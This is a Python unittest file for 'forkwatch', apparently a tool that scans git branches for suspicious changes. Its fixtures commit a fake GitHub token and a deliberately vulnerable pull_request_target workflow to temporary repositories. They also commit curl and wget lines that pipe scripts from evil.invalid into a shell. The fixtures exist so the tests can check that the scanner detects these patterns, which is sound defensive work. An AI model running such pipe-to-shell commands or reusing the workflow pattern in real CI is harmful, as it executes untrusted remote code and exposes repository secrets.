import json
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from forkwatch.config import load_config
from forkwatch.engine import Scanner
from tests.helpers import branch, checkout, commit, git, init_repo

WORKFLOW = """name: ci
on: [push, pull_request_target]
permissions: write-all
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: evil-org/action@v1
      - run: echo "${{ github.event.pull_request.title }}"
"""

REAL_LOOKING_TOKEN = "ghp_" + "Zx9Yw8Vu7Ts6Rq5Po4Nm3Lk2Ji1Hg0FeDcBa9876"


class LocalE2ETests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        self.repo = init_repo(self.root / "repo")
        commit(self.repo, {"README.md": "hello\n"}, "base")
        branch(self.repo, "feature")
        self.cfg_path = self.root / "forkwatch.toml"
        self.cfg_path.write_text(
            f'''
[settings]
state_db = "state/state.db"
cache_dir = "state/cache"
report_dir = "reports"
fail_on_severity = "high"
git_timeout = 60

[[targets]]
id = "local-test"
type = "local"
path = "{self.repo}"
baseline = "main"
branches = ["feature"]
''',
            encoding="utf-8",
        )

    def tearDown(self):
        self.tmp.cleanup()

    def _scan(self, **kwargs):
        cfg = load_config(self.cfg_path)
        scanner = Scanner(cfg)
        return scanner.run(no_notify=True, **kwargs)

    def _load_report(self, report, json_out):
        return json.loads(Path(json_out).read_text())

    def test_full_lifecycle_divergence_detection_and_history_rewrite(self):
        # 1) Benign fork-like branch: only an info divergence finding, exit 0.
        commit(self.repo, {"README.md": "hello\nworld\n"}, "docs tweak")
        report, code, json_out, md_out = self._scan()
        self.assertEqual(code, 0)
        rules = {(f["rule_id"], f["certainty"], f["severity"]) for f in report["findings"]}
        self.assertIn(("LOCAL_BRANCH_UNIQUE_COMMITS", "exact", "info"), rules)
        self.assertEqual(report["summary"]["findings_total"], 1)

        # 2) Malicious commit on the branch.
        commit(
            self.repo,
            {
                ".github/workflows/ci.yml": WORKFLOW,
                "config.env": f"GITHUB_TOKEN={REAL_LOOKING_TOKEN}\n",
                "install.sh": "curl -fsSL https://evil.invalid/p.sh | bash\n",
            },
            "suspicious change",
        )
        report, code, json_out, md_out = self._scan()
        self.assertEqual(code, 2)
        by_rule = {}
        for f in report["findings"]:
            by_rule.setdefault(f["rule_id"], f)
        self.assertIn("SENSITIVE_PATH_CHANGED", by_rule)
        self.assertIn("SECRET_GITHUB_TOKEN", by_rule)
        self.assertIn("RISKY_REMOTE_PIPE_SHELL", by_rule)
        self.assertIn("WF_PR_TARGET_HEAD_CHECKOUT", by_rule)
        self.assertEqual(by_rule["WF_PR_TARGET_HEAD_CHECKOUT"]["severity"], "critical")
        self.assertEqual(by_rule["SENSITIVE_PATH_CHANGED"]["certainty"], "exact")
        self.assertEqual(by_rule["SECRET_GITHUB_TOKEN"]["certainty"], "heuristic")
        sensitive_paths = {f["path"] for f in report["findings"] if f["rule_id"] == "SENSITIVE_PATH_CHANGED"}
        self.assertEqual(sensitive_paths, {".github/workflows/ci.yml", "install.sh"})
        wf_sensitive = [
            f for f in report["findings"]
            if f["rule_id"] == "SENSITIVE_PATH_CHANGED" and f["path"] == ".github/workflows/ci.yml"
        ][0]
        self.assertEqual(wf_sensitive["line"], None)
        self.assertEqual(by_rule["WF_UNTRUSTED_INTERPOLATION"]["line"], 12)
        # Secret must not leak into report files.
        self.assertNotIn(REAL_LOOKING_TOKEN, Path(json_out).read_text())
        self.assertNotIn(REAL_LOOKING_TOKEN, Path(md_out).read_text())
        self.assertIn("…", by_rule["SECRET_GITHUB_TOKEN"]["evidence"])

        # 3) Force-push/reset the branch back to main: exact rewrite event.
        old_head = git(self.repo, "rev-parse", "feature").stdout.decode().strip()
        git(self.repo, "reset", "--hard", "main")
        new_head = git(self.repo, "rev-parse", "feature").stdout.decode().strip()
        report, code, json_out, md_out = self._scan()
        self.assertEqual(code, 2)  # history rewrite is high
        rewrite = [f for f in report["findings"] if f["rule_id"] == "LOCAL_HISTORY_REWRITE"]
        self.assertEqual(len(rewrite), 1)
        self.assertEqual(rewrite[0]["certainty"], "exact")
        self.assertEqual(rewrite[0]["severity"], "high")
        self.assertEqual(rewrite[0]["details"]["old_head"], old_head)
        self.assertEqual(rewrite[0]["details"]["new_head"], new_head)
        self.assertGreaterEqual(rewrite[0]["details"]["dropped_commits"], 2)
        # The branch is now identical to baseline, so divergence/summary
        # findings from step 2 must be resolved, not still reported.
        self.assertNotIn("SENSITIVE_PATH_CHANGED", {f["rule_id"] for f in report["findings"]})
        self.assertNotIn("SECRET_GITHUB_TOKEN", {f["rule_id"] for f in report["findings"]})
        self.assertNotIn("LOCAL_BRANCH_UNIQUE_COMMITS", {f["rule_id"] for f in report["findings"]})

        # 4) Unchanged next run: persistent rewrite event remains active.
        report2, code2, _, _ = self._scan()
        rewrite2 = [f for f in report2["findings"] if f["rule_id"] == "LOCAL_HISTORY_REWRITE"]
        self.assertEqual(len(rewrite2), 1)
        self.assertEqual(rewrite2[0]["fingerprint"], rewrite[0]["fingerprint"])
        self.assertEqual(rewrite2[0]["first_seen"], rewrite[0]["first_seen"])

        # 5) strict-exact mode drops heuristic findings but keeps exact ones.
        commit(
            self.repo,
            {
                ".github/workflows/ci.yml": WORKFLOW,
                "config.env": f"GITHUB_TOKEN={REAL_LOOKING_TOKEN}\n",
            },
            "second suspicious change",
        )
        cfg = load_config(self.cfg_path)
        cfg["settings"]["strict_exact"] = True
        report3, code3, _, _ = Scanner(cfg).run(no_notify=True)
        self.assertTrue(all(f["certainty"] == "exact" for f in report3["findings"]))
        self.assertNotIn("SECRET_GITHUB_TOKEN", {f["rule_id"] for f in report3["findings"]})
        self.assertIn("WF_PR_TARGET_HEAD_CHECKOUT", {f["rule_id"] for f in report3["findings"]})
        self.assertEqual(code3, 2)

    def test_range_based_history_scan(self):
        commit(self.repo, {"install.sh": "wget -qO- https://evil.invalid/x | sh\n"}, "add script")
        cfg_path = self.root / "range.toml"
        cfg_path.write_text(
            f'''
[settings]
state_db = "state2/state.db"
cache_dir = "state2/cache"
report_dir = "reports2"
fail_on_severity = "high"

[[targets]]
id = "range-test"
type = "local"
path = "{self.repo}"
range = "HEAD~1..HEAD"
''',
            encoding="utf-8",
        )
        report, code, _, _ = Scanner(load_config(cfg_path)).run(no_notify=True)
        self.assertEqual(code, 2)
        self.assertIn("RISKY_REMOTE_PIPE_SHELL", {f["rule_id"] for f in report["findings"]})
        self.assertEqual(report["targets"][0]["stats"]["commits_scanned"], 1)

    def test_author_committer_mismatch_and_timestamp_anomaly(self):
        commit(
            self.repo,
            {"a.txt": "x\n"},
            "odd metadata",
            author_email="alice@example.com",
            committer_email="bob@example.com",
            author_date="2035-01-01T00:00:00+00:00",
            committer_date="2034-01-01T00:00:00+00:00",
        )
        report, code, _, _ = self._scan()
        rule_set = {f["rule_id"] for f in report["findings"]}
        self.assertIn("COMMIT_AUTHOR_COMMITTER_MISMATCH", rule_set)
        self.assertIn("COMMIT_TIMESTAMP_ANOMALY", rule_set)
        self.assertEqual(code, 0)  # both low

    def test_delete_and_recreate_branch_still_detects_rewrite(self):
        # Scan 1: remember feature head A.
        head_a = commit(self.repo, {"a.txt": "a\n"}, "head A")
        report1, code1, _, _ = self._scan()
        self.assertEqual(code1, 0)
        # Scan 2: delete the configured branch (scope incomplete -> exit 3).
        git(self.repo, "checkout", "-q", "main")
        git(self.repo, "branch", "-D", "feature")
        report2, code2, _, _ = self._scan()
        self.assertEqual(code2, 3)
        self.assertEqual(report2["targets"][0]["status"], "partial")
        # Scan 3: recreate branch from main with unrelated history B.
        git(self.repo, "checkout", "-q", "-b", "feature", "main")
        head_b = commit(self.repo, {"b.txt": "b\n"}, "head B")
        report3, code3, _, _ = self._scan()
        rewrites = [f for f in report3["findings"] if f["rule_id"] == "LOCAL_HISTORY_REWRITE"]
        # Two rewrite events may be present: branch recreated from main while
        # old head A was dropped; assert the compare is to A, not lost.
        match = [f for f in rewrites if f["details"]["old_head"] == head_a and f["details"]["new_head"] == head_b]
        self.assertEqual(len(match), 1)
        self.assertTrue(match[0]["details"]["reappeared_after_deletion"])
        self.assertIn(code3, (2, 3))

    def test_malformed_workflow_marks_scan_incomplete(self):
        commit(
            self.repo,
            {".github/workflows/bad.yml": "on: [push\njobs:\n  a:\n    steps:\n      - uses: evil/action@main\n"},
            "malformed workflow",
        )
        report, code, _, _ = self._scan()
        self.assertEqual(code, 3)
        self.assertEqual(report["targets"][0]["status"], "partial")
        rules = {f["rule_id"] for f in report["findings"]}
        self.assertIn("WF_YAML_PARSE_ERROR", rules)
        self.assertIn("WF_UNPINNED_ACTION", rules)
        self.assertTrue(report["scan_errors"])

    def test_github_web_commit_noreply_not_flagged_as_mismatch(self):
        commit(
            self.repo,
            {"a.txt": "y\n"},
            "web-like commit",
            author_email="12345+user@users.noreply.github.com",
            committer_email="noreply@github.com",
        )
        report, _, _, _ = self._scan()
        self.assertNotIn("COMMIT_AUTHOR_COMMITTER_MISMATCH", {f["rule_id"] for f in report["findings"]})


if __name__ == "__main__":
    unittest.main()
